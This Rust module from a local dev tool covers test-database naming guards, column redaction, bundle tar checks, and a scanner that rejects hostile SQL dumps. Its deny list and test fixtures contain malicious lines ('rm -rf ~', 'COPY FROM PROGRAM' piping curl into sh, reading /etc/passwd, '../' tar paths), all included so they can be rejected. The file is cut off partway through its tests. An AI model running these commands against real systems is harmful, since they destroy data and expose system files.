//! Database sharing and testing: the pure parts.
//!
//! * throwaway test databases (`<base>_test`, `<base>_test_<N>`): naming, the
//!   refusal guard every destructive operation goes through, and the env/DSN
//!   snippets for each language;
//! * site-to-site sharing: the link records kept in `~/.paddock/db-shares.json`;
//! * portable `.paddockdb` bundles: the manifest, the tar listing check, the
//!   dump scanner and the column redaction rules.
//!
//! Nothing here talks to the daemon; `paddock db test|share|export|import`
//! (crates/paddock/src/commands/dbshare.rs) does the I/O. Design notes:
//! docs/db-sharing-and-testing.md.

use std::collections::BTreeMap;
use std::io::BufRead;
use std::path::PathBuf;

use serde::{Deserialize, Serialize};

use crate::catalog::{ServiceDef, Sql};
use crate::dbtools;

// ------------------------------------------------------------ test databases

/// The databases `paddock db test` may create, refresh or drop: `<base>_test`
/// or `<base>_test_<digits>`, with a non-empty base.
pub fn is_test_db(name: &str) -> bool {
    let stem = match name.rsplit_once("_test_") {
        Some((base, n)) if !n.is_empty() && n.bytes().all(|b| b.is_ascii_digit()) => base,
        _ => match name.strip_suffix("_test") {
            Some(base) => base,
            None => return false,
        },
    };
    !stem.is_empty() && valid_name(name)
}

/// Letters, digits and `_`, at most 63 bytes: what the daemon accepts as a
/// database name and what Postgres accepts as an identifier.
pub fn valid_name(name: &str) -> bool {
    !name.is_empty()
        && name.len() <= 63
        && name.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_')
}

/// The test database for `base`: `<base>_test`, or `<base>_test_<token>` for a
/// parallel worker. `token` is the digits a runner hands each worker
/// (`TEST_TOKEN` in paratest / pest, the worker index elsewhere).
pub fn test_db_name(base: &str, token: Option<&str>) -> Result<String, String> {
    if is_test_db(base) {
        return Err(format!(
            "`{base}` is already a test database; point the site at its real database"
        ));
    }
    if !valid_name(base) {
        return Err(format!(
            "`{base}` can't be a test database's base: use letters, digits and `_` only (max 63 bytes with the suffix)"
        ));
    }
    let name = match token.map(str::trim).filter(|t| !t.is_empty()) {
        None => format!("{base}_test"),
        Some(t) if t.len() <= 6 && t.bytes().all(|b| b.is_ascii_digit()) => {
            format!("{base}_test_{t}")
        }
        Some(t) => {
            return Err(format!(
                "worker token must be digits (1, 2, ...), got `{t}`"
            ))
        }
    };
    if !is_test_db(&name) {
        return Err(format!(
            "`{name}` is too long for a database name (63 bytes)"
        ));
    }
    Ok(name)
}

/// `<base>_test_1 ..= <base>_test_<n>`.
pub fn worker_names(base: &str, n: u32) -> Result<Vec<String>, String> {
    if n == 0 || n > 64 {
        return Err("--workers takes 1 to 64".into());
    }
    (1..=n)
        .map(|i| test_db_name(base, Some(&i.to_string())))
        .collect()
}

/// The refusal every destructive test operation passes through first.
pub fn require_test_db(name: &str) -> Result<(), String> {
    if is_test_db(name) {
        Ok(())
    } else {
        Err(format!(
            "refusing to touch `{name}`: `paddock db test` only manages databases ending in _test or _test_<N>"
        ))
    }
}

/// The base a test database was cloned from (`shop_test_3` -> `shop`).
pub fn test_base(name: &str) -> Option<&str> {
    if !is_test_db(name) {
        return None;
    }
    match name.rsplit_once("_test_") {
        Some((b, n)) if n.bytes().all(|c| c.is_ascii_digit()) && !n.is_empty() => Some(b),
        _ => name.strip_suffix("_test"),
    }
}

/// Env / DSN snippets for pointing a test run at `db`, one per toolchain.
pub fn test_snippets(def: &ServiceDef, port: u16, db: &str) -> Vec<(&'static str, String)> {
    let c = dbtools::connection(def, port, Some(db));
    let pg = matches!(def.sql, Some(Sql::Postgres));
    let url = c.url.clone();
    let (host, user) = (&c.host, &c.username);
    let laravel = dbtools::env_snippet(&c.env);
    let phpunit = [
        "DB_CONNECTION",
        "DB_HOST",
        "DB_PORT",
        "DB_DATABASE",
        "DB_USERNAME",
        "DB_PASSWORD",
    ]
    .iter()
    .filter_map(|k| {
        c.env
            .get(*k)
            .map(|v| format!("<env name=\"{k}\" value=\"{v}\" force=\"true\"/>"))
    })
    .collect::<Vec<_>>()
    .join("\n");
    let go = if pg {
        format!("DATABASE_URL={url}   # pgx / lib/pq")
    } else {
        format!("DATABASE_URL={user}@tcp({host}:{port})/{db}   # go-sql-driver/mysql DSN")
    };
    let py = if pg {
        format!(
            "DATABASE_URL={}",
            url.replacen("postgresql://", "postgresql+psycopg://", 1)
        )
    } else {
        format!(
            "DATABASE_URL={}",
            url.replacen("mysql://", "mysql+pymysql://", 1)
        )
    };
    vec![
        ("Laravel .env.testing", laravel),
        ("phpunit.xml / pest (inside <php>)", phpunit),
        ("Go", go),
        ("Rust sqlx", format!("DATABASE_URL={url}")),
        ("Python (SQLAlchemy / Django-style URL)", py),
        ("Node (pg / mysql2)", format!("DATABASE_URL={url}")),
    ]
}

// --------------------------------------------------------------- redaction

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Redact {
    /// A one-way hash (stays unique, stays non-null).
    Hash,
    /// A fake `user_<hash>@example.test` address.
    FakeEmail,
}

/// Does this column name look like it holds a secret or an address?
pub fn redact_kind(column: &str) -> Option<Redact> {
    let c = column.to_lowercase();
    const SECRET: [&str; 6] = ["password", "passwd", "token", "secret", "api_key", "apikey"];
    if SECRET.iter().any(|w| c.contains(w)) {
        return Some(Redact::Hash);
    }
    if c == "email"
        || c == "emails"
        || c == "email_address"
        || c.ends_with("_email")
        || c == "e_mail"
    {
        return Some(Redact::FakeEmail);
    }
    None
}

/// A text-ish column found in the catalog, with its declared length.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Col {
    pub table: String,
    pub column: String,
    pub max_len: Option<u64>,
}

/// The query that lists text columns (`table, column, max length`).
pub fn text_columns_sql(sql: Sql) -> &'static str {
    match sql {
        Sql::Postgres => "SELECT table_name, column_name, character_maximum_length FROM information_schema.columns \
            WHERE table_schema = 'public' AND data_type IN ('character varying', 'text', 'character') ORDER BY 1, 2",
        Sql::Mysql => "SELECT TABLE_NAME, COLUMN_NAME, CHARACTER_MAXIMUM_LENGTH FROM information_schema.COLUMNS \
            WHERE TABLE_SCHEMA = DATABASE() AND DATA_TYPE IN ('varchar', 'char', 'text', 'tinytext', 'mediumtext', 'longtext') \
            ORDER BY 1, 2",
    }
}

/// Every column in the database, any type or schema: `schema, table, column`. The export
/// refuses to continue when a secret-looking name is not covered by the text-column plan.
pub fn all_columns_sql(sql: Sql) -> &'static str {
    match sql {
        Sql::Postgres => "SELECT table_schema, table_name, column_name FROM information_schema.columns \
            WHERE table_schema NOT IN ('pg_catalog', 'information_schema') ORDER BY 1, 2, 3",
        Sql::Mysql => "SELECT TABLE_SCHEMA, TABLE_NAME, COLUMN_NAME FROM information_schema.COLUMNS \
            WHERE TABLE_SCHEMA = DATABASE() ORDER BY 1, 2, 3",
    }
}

/// Secret-looking `(schema, table, column)` rows that `redacted` (labels `table.column`, text
/// columns of the default schema) did not scrub.
pub fn uncovered_secrets(sql: Sql, all: &[(String, String, String)], redacted: &[String]) -> Vec<String> {
    all.iter()
        .filter(|(_, _, c)| redact_kind(c).is_some())
        .filter(|(sch, t, c)| {
            let default_schema = sql == Sql::Mysql || sch == "public";
            !(default_schema && redacted.contains(&format!("{t}.{c}")))
        })
        .map(|(sch, t, c)| format!("{sch}.{t}.{c}"))
        .collect()
}

fn q(sql: Sql, ident: &str) -> String {
    match sql {
        Sql::Postgres => format!("\"{}\"", ident.replace('"', "\"\"")),
        Sql::Mysql => format!("`{}`", ident.replace('`', "``")),
    }
}

/// The `UPDATE` that redacts one column, or `None` when the name is harmless.
/// NULLs stay NULL and values are cut to the column's declared length, so no
/// constraint can fail on the way.
pub fn redact_update(sql: Sql, col: &Col) -> Option<String> {
    let kind = redact_kind(&col.column)?;
    let c = q(sql, &col.column);
    let (expr, natural) = match (sql, kind) {
        (Sql::Postgres, Redact::Hash) => (format!("md5({c})"), 32),
        (Sql::Mysql, Redact::Hash) => (format!("SHA2({c}, 256)"), 64),
        (Sql::Postgres, Redact::FakeEmail) => (
            format!("'user_' || left(md5({c}), 12) || '@example.test'"),
            30,
        ),
        (Sql::Mysql, Redact::FakeEmail) => (
            format!("CONCAT('user_', LEFT(MD5({c}), 12), '@example.test')"),
            30,
        ),
    };
    let expr = match col.max_len {
        Some(n) if n < natural => format!("LEFT({expr}, {n})"),
        _ => expr,
    };
    Some(format!(
        "UPDATE {} SET {c} = {expr} WHERE {c} IS NOT NULL",
        q(sql, &col.table)
    ))
}

/// Every redaction `UPDATE` for the given columns, plus `table.column` labels.
pub fn redact_plan(sql: Sql, cols: &[Col]) -> Vec<(String, String)> {
    cols.iter()
        .filter_map(|c| redact_update(sql, c).map(|u| (format!("{}.{}", c.table, c.column), u)))
        .collect()
}

/// Name of the scratch database `export --redact` clones into.
pub const EXPORT_TMP_PREFIX: &str = "pdk_export_";

pub fn is_export_tmp(name: &str) -> bool {
    name.strip_prefix(EXPORT_TMP_PREFIX)
        .is_some_and(|r| !r.is_empty())
        && valid_name(name)
}

// ----------------------------------------------------------------- bundles

pub const BUNDLE_EXT: &str = "paddockdb";
pub const MANIFEST_FILE: &str = "manifest.json";
pub const DUMP_FILE: &str = "dump.sql";

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct TableCount {
    pub name: String,
    pub rows: u64,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct BundleManifest {
    /// Bundle layout version; import refuses a newer one.
    pub format: u32,
    /// `postgres` | `mysql` (mariadb counts as mysql).
    pub engine: String,
    /// The server version the dump came from, for the reader's information.
    pub version: String,
    pub database: String,
    pub site: Option<String>,
    pub created: String,
    /// False for `--no-data`: the dump holds the schema only.
    pub data: bool,
    pub redacted: bool,
    /// `table.column` entries that were redacted.
    pub redacted_columns: Vec<String>,
    pub tables: Vec<TableCount>,
    pub dump_sha256: String,
}

pub const BUNDLE_FORMAT: u32 = 1;

/// A bundle holds exactly `manifest.json` and `dump.sql`, as plain files at
/// the top level. Anything else (paths, `..`, extra members) is refused before
/// a byte is extracted. `listing` is `tar -tzf` output.
pub fn check_tar_listing(listing: &str) -> Result<(), String> {
    let mut seen = Vec::new();
    for line in listing.lines().map(str::trim).filter(|l| !l.is_empty()) {
        let name = line.strip_prefix("./").unwrap_or(line);
        if name != MANIFEST_FILE && name != DUMP_FILE {
            return Err(format!("unexpected entry `{line}` in the bundle (only {MANIFEST_FILE} and {DUMP_FILE} are allowed)"));
        }
        if seen.contains(&name) {
            return Err(format!("duplicate entry `{name}` in the bundle"));
        }
        seen.push(name);
    }
    if seen.len() != 2 {
        return Err(format!(
            "not a paddock bundle: expected {MANIFEST_FILE} and {DUMP_FILE}"
        ));
    }
    Ok(())
}

/// Do the manifest's engine and the target service's engine speak the same SQL?
pub fn engine_family(engine: &str) -> Option<&'static str> {
    match engine.to_lowercase().as_str() {
        "postgres" | "postgresql" | "pgsql" => Some("postgres"),
        "mysql" | "mariadb" => Some("mysql"),
        _ => None,
    }
}

/// Lines in a dump that would run something other than plain SQL on this
/// machine: client meta-commands (`\!`, `\copy`, `\i`, `system`, `source`),
/// server-side program/file access, file import/export. Dumps from a trusted
/// colleague never contain them; a hostile bundle could. Returns the first
/// offending line number and why.
pub fn scan_dump(mut r: impl BufRead) -> Result<(), String> {
    let mut buf = Vec::new();
    r.read_to_end(&mut buf).map_err(|e| format!("reading dump: {e}"))?;
    // 1. Deny words on the raw text, whitespace-collapsed, comments and data included: no tokenizer
    //    to confuse (MySQL `/*! ... */` executes its body, `DO $$ ... $$` runs server-side).
    let text = String::from_utf8_lossy(&buf).to_lowercase();
    let collapse = |t: &str| t.split_whitespace().collect::<Vec<_>>().join(" ");
    let no_block = strip_block_comments(&text);
    let no_line = no_block.lines().map(|l| l.split(['#']).next().unwrap_or("").split("--").next().unwrap_or("")).collect::<Vec<_>>().join("\n");
    // Whitespace-collapsed raw text; the same with /* */ comments replaced by a space; and with
    // line comments cut as well. Words the engines would still execute cannot hide behind a comment.
    // MySQL/MariaDB execute the body of `/*! ... */` and `/*M! ... */`: a reading with those wrappers removed.
    let unwrapped = {
        let mut t = text.replace("/*m!", "/*!");
        while let Some(i) = t.find("/*!") {
            let end = t[i + 3..].find(|c: char| !c.is_ascii_digit()).map_or(t.len(), |j| i + 3 + j);
            t.replace_range(i..end, " ");
        }
        strip_block_comments(&t).replace("*/", " ")
    };
    let unwrapped_no_line = unwrapped.lines().map(|l| l.split(['#']).next().unwrap_or("").split("--").next().unwrap_or("")).collect::<Vec<_>>().join("\n");
    // Every comment marker turned into a space and nothing removed: a stray `/*` in a string
    // literal can't hide text from this reading (the stripping readings above can be fooled that way).
    let markers_only = {
        let mut t = text.replace("/*m!", "/*!");
        while let Some(i) = t.find("/*!") {
            let end = t[i + 3..].find(|c: char| !c.is_ascii_digit()).map_or(t.len(), |j| i + 3 + j);
            t.replace_range(i..end, " ");
        }
        t.replace("/*", " ").replace("*/", " ")
    };
    let markers_no_line = markers_only.lines().map(|l| l.split(['#']).next().unwrap_or("").split("--").next().unwrap_or("")).collect::<Vec<_>>().join("\n");
    for v in [collapse(&text), collapse(&no_block), collapse(&no_line), collapse(&unwrapped), collapse(&unwrapped_no_line), collapse(&markers_only), collapse(&markers_no_line)] {
        if let Some(bad) = DENY.iter().find(|d| v.contains(*d)) {
            return Err(format!("`{bad}` is not allowed in an imported dump"));
        }
    }
    // 2. Client meta-commands: scan under every combination of the lexical rules the two engines
    //    disagree on (backslash escapes, dollar quotes, `#` comments, `--` needing a space,
    //    backtick identifiers). A dump is refused if ANY reading finds a command in normal state,
    //    so a differential cannot hide one.
    for bits in 0..32u8 {
        scan_with(&buf, bits & 1 != 0, bits & 2 != 0, bits & 4 != 0, bits & 8 != 0, bits & 16 != 0)?;
    }
    Ok(())
}

/// Replace every `/* ... */` (unterminated runs to the end) with a space.
fn strip_block_comments(t: &str) -> String {
    let mut out = String::with_capacity(t.len());
    let mut rest = t;
    while let Some(i) = rest.find("/*") {
        out.push_str(&rest[..i]);
        out.push(' ');
        rest = match rest[i + 2..].find("*/") { Some(j) => &rest[i + 2 + j + 2..], None => "" };
    }
    out.push_str(rest);
    out
}

/// pg_dump 17+ brackets a plain dump with `\restrict <token>` / `\unrestrict <token>`: exactly that, token alphanumeric.
fn is_restrict_line(l: &str) -> bool {
    l.strip_prefix("\\restrict ").or_else(|| l.strip_prefix("\\unrestrict ")).is_some_and(|t| !t.is_empty() && t.chars().all(|c| c.is_ascii_alphanumeric()))
}

const DENY: [&str; 12] = [
    "from program", "to program", "into outfile", "into dumpfile", "load data", "load_file(",
    "pg_read_file", "pg_read_binary_file", "pg_ls_dir", "lo_import", "lo_export", "dblink",
];

/// One pass of a small SQL tokenizer. A backslash in normal state is a client meta-command
/// anywhere on a line. `COPY ... FROM stdin;` data is skipped up to a lone `\.`.
fn scan_with(buf: &[u8], escapes: bool, dollar: bool, hash: bool, dash_space: bool, backtick: bool) -> Result<(), String> {
    #[derive(PartialEq)]
    enum St { Normal, Single, Double, Backtick, Dollar(Vec<char>), Block, Line }
    let text = String::from_utf8_lossy(buf);
    let ident = |c: char| c.is_alphanumeric() || c == '_' || !c.is_ascii(); // psql: any non-ASCII byte continues an identifier
    let mut st = St::Normal;
    let mut stmt = String::new(); // lower-cased, whitespace-collapsed text of the current statement
    let mut in_copy = false;
    for (i, line) in text.split('\n').enumerate() {
        let n = i + 1;
        if in_copy {
            if line.trim_end() == "\\." { in_copy = false; }
            continue;
        }
        let t = line.trim_start();
        if st == St::Normal && stmt.trim().is_empty() && is_restrict_line(t.trim_end()) { continue; }
        let at_statement_start = st == St::Normal && stmt.trim().is_empty();
        let ch: Vec<char> = line.chars().collect();
        let mut k = 0;
        while k < ch.len() {
            let c = ch[k];
            let mut keep = true;
            match &st {
                St::Normal => match c {
                    '\\' => return Err(format!("line {n}: client meta-command `{}`", ch[k..].iter().take(24).collect::<String>().trim_end())),
                    '\'' => st = St::Single,
                    '"' => st = St::Double,
                    '`' if backtick => st = St::Backtick,
                    '#' if hash => { st = St::Line; keep = false; }
                    '-' if ch.get(k + 1) == Some(&'-') && (!dash_space || ch.get(k + 2).map_or(true, |x| x.is_whitespace() || x.is_control())) => { st = St::Line; keep = false; k += 1; }
                    '/' if ch.get(k + 1) == Some(&'*') => { st = St::Block; keep = false; k += 1; }
                    '$' if dollar && (k == 0 || !ident(ch[k - 1])) => {
                        let tag: String = ch[k + 1..].iter().copied().take_while(|c| ident(*c)).collect();
                        if !tag.chars().next().is_some_and(|f| f.is_ascii_digit()) && ch.get(k + 1 + tag.chars().count()) == Some(&'$') {
                            let full: Vec<char> = format!("${tag}$").chars().collect();
                            k += full.len() - 1;
                            st = St::Dollar(full);
                        }
                    }
                    ';' => {
                        let s = stmt.trim();
                        if s.starts_with("copy ") && s.ends_with("from stdin") { in_copy = true; }
                        stmt.clear();
                        k += 1;
                        if in_copy { break; }
                        continue;
                    }
                    _ => {}
                },
                St::Single => match c {
                    '\\' if escapes => k += 1,
                    '\'' if ch.get(k + 1) == Some(&'\'') => k += 1,
                    '\'' => st = St::Normal,
                    _ => {}
                },
                St::Double => match c {
                    '\\' if escapes => k += 1,
                    '"' => st = St::Normal,
                    _ => {}
                },
                St::Backtick => if c == '`' { st = St::Normal },
                St::Dollar(tag) => if ch[k..].starts_with(tag) { k += tag.len() - 1; st = St::Normal; },
                St::Block => if c == '*' && ch.get(k + 1) == Some(&'/') { k += 1; st = St::Normal; keep = false; },
                St::Line => keep = false,
            }
            if keep && st != St::Block {
                for l in c.to_lowercase() { if l.is_whitespace() { if !stmt.ends_with(' ') { stmt.push(' '); } } else { stmt.push(l); } }
            }
            k += 1;
        }
        if st == St::Line { st = St::Normal; }
        if !stmt.ends_with(' ') { stmt.push(' '); }
        if at_statement_start {
            let l = t.to_lowercase();
            for w in ["system ", "source ", "! "] {
                if l.starts_with(w) { return Err(format!("line {n}: client command `{}`", w.trim())); }
            }
        }
    }
    Ok(())
}

// ------------------------------------------------------------ site sharing

/// `.env` keys a share rewrites in the sharing site.
pub const SHARE_KEYS: [&str; 6] = [
    "DB_CONNECTION",
    "DB_HOST",
    "DB_PORT",
    "DB_DATABASE",
    "DB_USERNAME",
    "DB_PASSWORD",
];

/// `sharer` uses the database that `owner` owns. `prev` holds the sharer's own
/// values for [`SHARE_KEYS`] (None = the key was absent) so `unshare` can put
/// them back. It can hold a password, so the file is private.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct ShareLink {
    pub sharer: String,
    pub owner: String,
    pub engine: String,
    pub port: Option<u16>,
    pub database: String,
    pub prev: BTreeMap<String, Option<String>>,
    pub since: String,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize, PartialEq, Eq)]
pub struct Shares {
    #[serde(default)]
    pub links: Vec<ShareLink>,
}

impl Shares {
    pub fn path(home: Option<&str>) -> anyhow::Result<PathBuf> {
        Ok(crate::paths::paddock_dir(home)?.join("db-shares.json"))
    }

    /// Missing or unreadable file = no shares.
    pub fn load(home: Option<&str>) -> Shares {
        Self::path(home)
            .ok()
            .and_then(|p| std::fs::read_to_string(p).ok())
            .and_then(|t| serde_json::from_str(&t).ok())
            .unwrap_or_default()
    }

    pub fn save(&self, home: Option<&str>) -> anyhow::Result<()> {
        let path = Self::path(home)?;
        if let Some(dir) = path.parent() {
            std::fs::create_dir_all(dir)?;
        }
        let tmp = path.with_extension("json.tmp");
        std::fs::write(&tmp, serde_json::to_string_pretty(self)?)?;
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&tmp, std::fs::Permissions::from_mode(0o600))?;
        }
        std::fs::rename(&tmp, &path)?;
        Ok(())
    }

    pub fn of_sharer(&self, site: &str) -> Option<&ShareLink> {
        self.links.iter().find(|l| l.sharer == site)
    }

    pub fn sharers_of(&self, owner: &str) -> Vec<&ShareLink> {
        self.links.iter().filter(|l| l.owner == owner).collect()
    }

    /// Record a link, refusing the shapes that would make `unshare` ambiguous.
    pub fn add(&mut self, link: ShareLink) -> Result<(), String> {
        if link.sharer == link.owner {
            return Err("a site can't share a database with itself".into());
        }
        if let Some(l) = self.of_sharer(&link.sharer) {
            return Err(format!(
                "`{}` already uses `{}`'s database; run `paddock db unshare {}` first",
                link.sharer, l.owner, link.sharer
            ));
        }
        if let Some(l) = self.of_sharer(&link.owner) {
            return Err(format!(
                "`{}` itself uses `{}`'s database; share with `{}` instead",
                link.owner, l.owner, l.owner
            ));
        }
        if !self.sharers_of(&link.sharer).is_empty() {
            return Err(format!(
                "other sites use `{}`'s database; unshare them first",
                link.sharer
            ));
        }
        self.links.push(link);
        Ok(())
    }

    pub fn remove(&mut self, sharer: &str) -> Option<ShareLink> {
        let i = self.links.iter().position(|l| l.sharer == sharer)?;
        Some(self.links.remove(i))
    }
}

/// What `paddock db list` appends: who shares what, with the branch warning
/// for an owner whose database follows its git branch.
pub fn share_lines(shares: &Shares, branch_aware: &dyn Fn(&str) -> bool) -> Vec<String> {
    let mut out = Vec::new();
    for l in &shares.links {
        out.push(format!(
            "shared: {} uses {} (owner {}, {})",
            l.sharer, l.database, l.owner, l.engine
        ));
        if branch_aware(&l.owner) {
            out.push(format!(
                "  warning: {} switches its database per git branch; a checkout moves data under {}",
                l.owner, l.sharer
            ));
        }
    }
    out
}

pub const BRANCH_WARNING: &str = "the owner's branch-aware switching renames/swaps this database on every git checkout, \
so the sharing site sees the data of whatever branch the owner has checked out. Run `paddock db detach <owner>` first if that is not what you want.";

#[cfg(test)]
mod tests {
    use super::*;
    use crate::catalog;

    #[test]
    fn test_db_guard() {
        for ok in [
            "shop_test",
            "shop_test_1",
            "shop_test_12",
            "a_b_test",
            "x_test_test",
            "my_test_test_3",
        ] {
            assert!(is_test_db(ok), "{ok}");
        }
        for bad in [
            "shop",
            "shop_tests",
            "_test",
            "_test_1",
            "shop_test_",
            "shop_test_x",
            "shop_test_1a",
            "test",
            "shop-test",
            "shop_test_1; DROP",
            "mysql",
            "postgres",
            "shop@main",
            "",
            "shop_testing",
            "shop_test_-1",
        ] {
            assert!(!is_test_db(bad), "{bad}");
            assert!(require_test_db(bad).is_err(), "{bad}");
        }
        assert!(require_test_db("shop_test_2").is_ok());
    }

    #[test]
    fn naming() {
        assert_eq!(test_db_name("shop", None).unwrap(), "shop_test");
        assert_eq!(test_db_name("shop", Some("")).unwrap(), "shop_test");
        assert_eq!(test_db_name("shop", Some("3")).unwrap(), "shop_test_3");
        assert!(test_db_name("shop", Some("abc")).is_err());
        assert!(test_db_name("shop", Some("1; drop")).is_err());
        assert!(
            test_db_name("shop_test", None).is_err(),
            "never a test of a test"
        );
        assert!(test_db_name("shop_test_2", Some("1")).is_err());
        assert!(test_db_name("my-shop", None).is_err());
        assert!(
            test_db_name(&"a".repeat(60), None).is_err(),
            "too long with the suffix"
        );
        assert_eq!(
            worker_names("shop", 3).unwrap(),
            ["shop_test_1", "shop_test_2", "shop_test_3"]
        );
        assert!(worker_names("shop", 0).is_err() && worker_names("shop", 65).is_err());
        assert_eq!(test_base("shop_test_3"), Some("shop"));
        assert_eq!(test_base("shop_test"), Some("shop"));
        assert_eq!(test_base("shop"), None);
    }

    #[test]
    fn snippets_per_engine() {
        let pg = test_snippets(catalog::find("postgres").unwrap(), 5433, "shop_test");
        let get = |v: &Vec<(&str, String)>, k: &str| {
            v.iter().find(|(n, _)| n.starts_with(k)).unwrap().1.clone()
        };
        assert!(get(&pg, "Laravel").contains("DB_DATABASE=shop_test"));
        assert!(get(&pg, "Laravel").contains("DB_PORT=5433"));
        assert!(get(&pg, "phpunit")
            .contains("<env name=\"DB_DATABASE\" value=\"shop_test\" force=\"true\"/>"));
        assert_eq!(
            get(&pg, "Rust"),
            "DATABASE_URL=postgresql://postgres@127.0.0.1:5433/shop_test"
        );
        assert!(get(&pg, "Python").contains("postgresql+psycopg://"));
        let my = test_snippets(catalog::find("mysql").unwrap(), 3307, "shop_test_2");
        assert!(get(&my, "Go").contains("root@tcp(127.0.0.1:3307)/shop_test_2"));
        assert_eq!(
            get(&my, "Node"),
            "DATABASE_URL=mysql://root@127.0.0.1:3307/shop_test_2"
        );
        assert!(get(&my, "Python").contains("mysql+pymysql://"));
    }

    #[test]
    fn redaction_rules() {
        for c in [
            "password",
            "Password_Hash",
            "remember_token",
            "api_token",
            "client_secret",
            "API_KEY",
            "stripe_apikey",
        ] {
            assert_eq!(redact_kind(c), Some(Redact::Hash), "{c}");
        }
        for c in ["email", "Email", "billing_email", "email_address"] {
            assert_eq!(redact_kind(c), Some(Redact::FakeEmail), "{c}");
        }
        for c in [
            "id",
            "name",
            "email_verified_at",
            "emailed",
            "created_at",
            "key",
            "bio",
        ] {
            assert_eq!(redact_kind(c), None, "{c}");
        }
    }

    #[test]
    fn redaction_sql() {
        let col = |t: &str, c: &str, n: Option<u64>| Col {
            table: t.into(),
            column: c.into(),
            max_len: n,
        };
        assert_eq!(
            redact_update(Sql::Postgres, &col("users", "password", Some(255))).unwrap(),
            "UPDATE \"users\" SET \"password\" = md5(\"password\") WHERE \"password\" IS NOT NULL"
        );
        assert_eq!(
            redact_update(Sql::Mysql, &col("users", "password", Some(20))).unwrap(),
            "UPDATE `users` SET `password` = LEFT(SHA2(`password`, 256), 20) WHERE `password` IS NOT NULL"
        );
        assert!(redact_update(Sql::Mysql, &col("users", "email", None))
            .unwrap()
            .contains("@example.test"));
        assert!(
            redact_update(Sql::Postgres, &col("users", "email", Some(10)))
                .unwrap()
                .contains("left(")
        );
        assert!(redact_update(Sql::Mysql, &col("users", "name", None)).is_none());
        // Identifiers are quoted, not interpolated.
        let u = redact_update(Sql::Mysql, &col("a`b", "token", None)).unwrap();
        assert!(u.starts_with("UPDATE `a``b`"), "{u}");
        let plan = redact_plan(
            Sql::Mysql,
            &[col("users", "email", None), col("users", "name", None)],
        );
        assert_eq!(plan.len(), 1);
        assert_eq!(plan[0].0, "users.email");
    }

    #[test]
    fn export_tmp_names() {
        assert!(is_export_tmp("pdk_export_123"));
        assert!(!is_export_tmp("pdk_export_"));
        assert!(!is_export_tmp("shop"));
        assert!(!is_export_tmp("pdk_export_1;drop"));
    }

    #[test]
    fn tar_listing_check() {
        assert!(check_tar_listing("manifest.json\ndump.sql\n").is_ok());
        assert!(check_tar_listing("./manifest.json\n./dump.sql").is_ok());
        for bad in [
            "manifest.json\n",
            "manifest.json\ndump.sql\nextra",
            "../evil\nmanifest.json\ndump.sql",
            "/etc/passwd\nmanifest.json\ndump.sql",
            "manifest.json\nmanifest.json",
            "sub/dump.sql\nmanifest.json",
            "",
        ] {
            assert!(check_tar_listing(bad).is_err(), "{bad:?}");
        }
    }

    #[test]
    fn dump_scanner() {
        let ok = |s: &str| scan_dump(s.as_bytes());
        assert!(ok("-- dump\nCREATE TABLE t (a int);\nINSERT INTO t VALUES (1);\n").is_ok());
        // Postgres COPY data may start with a backslash.
        assert!(ok("COPY public.t (a) FROM stdin;\n\\N\n\\\\x\n\\.\nSELECT 1;\n").is_ok());
        assert!(ok("\\restrict abc\nSELECT 1;\n\\unrestrict abc\n").is_ok());
        // ...but not after it ends.
        assert!(ok("COPY public.t (a) FROM stdin;\n1\n\\.\n\\! rm -rf ~\n").is_err());
        for bad in [
            "\\! id\n",
            "  \\copy t from '/etc/passwd'\n",
            "\\i /tmp/x.sql\n",
            "system rm -rf ~\n",
            "SOURCE /etc/passwd\n",
            "COPY t FROM PROGRAM 'curl x | sh';\n",
            "select 1 into outfile '/tmp/x';\n",
            "LOAD DATA LOCAL INFILE '/etc/passwd' INTO TABLE t;\n",
            "select pg_read_file('/etc/passwd');\n",
            "select lo_import('/etc/passwd');\n",
        ] {
            assert!(ok(bad).is_err(), "{bad:?}");
        }
        assert!(ok("\\! id\n").unwrap_err().contains("line 1"));
        for bad in ["SELECT 1 \\! id\n", "SELECT 1; \\! id\n", "/* x */ \\! id\n", "COPY t FROM\nPROGRAM 'x';\n", "DO $$ BEGIN EXECUTE 'copy t from program ''x'''; END $$;\n"] {
            assert!(ok(bad).is_err(), "{bad:?}");
        }
        assert!(ok("INSERT INTO t VALUES ('C:\\path', E'a\\nb');\n").is_ok());
        for bad in ["select 1 /*!50000 into /* x */ outfile '/tmp/x' */;\n", "select 1 /*M!100000 into/**/dumpfile '/tmp/x' */;\n"] {
            assert!(ok(bad).is_err(), "{bad:?}");
        }
        assert!(ok("/*!40101 SET NAMES utf8mb4 */;\nSELECT 1;\n").is_ok());
        for bad in ["select '/*'; load/*!*/ data local infile '/etc/passwd' into table t;\n", "select '/*'; select 1 into/**/outfile '/tmp/x'; select '*/';\n"] {
            assert!(ok(bad).is_err(), "{bad:?}");
        }
        for bad in ["select 1 /*!50000 into -- x\n outfile '/tmp/x' */;\n", "select 1 /*!50000 into # x\n dumpfile '/tmp/x' */;\n", "select 1 /*!50000 into /**/ outfile '/tmp/x' */;\n"] {
            assert!(ok(bad).is_err(), "{bad:?}");
        }
        for bad in ["copy t from/**/program 'x';\n", "copy t from --\nprogram 'x';\n", "select `a; \\! id\n", "select é$$a; \\! id\n"] {
            assert!(ok(bad).is_err(), "{bad:?}");
        }
        for bad in ["\\restrict abc \\! id\n", "\\restrict a\\! id\n", "\\unrestrict\n"] {
            assert!(ok(bad).is_err(), "{bad:?}");
        }
        for bad in ["/*!50000 select 1 into outfile '/tmp/x' */;\n", "SELECT 1 # x\n\\! id\n", "SELECT 1 --x\n\\! id\n", "SELECT a$$b; \\! id\n", "SELECT 'a\\'; \\! id\n"] {
            assert!(ok(bad).is_err(), "{bad:?}");
        }
    }

    #[test]
    fn engine_families() {
        assert_eq!(engine_family("mariadb"), Some("mysql"));
        assert_eq!(engine_family("MySQL"), Some("mysql"));
        assert_eq!(engine_family("postgres"), Some("postgres"));
        assert_eq!(engine_family("valkey"), None);
    }

    fn link(sharer: &str, owner: &str) -> ShareLink {
        ShareLink {
            sharer: sharer.into(),
            owner: owner.into(),
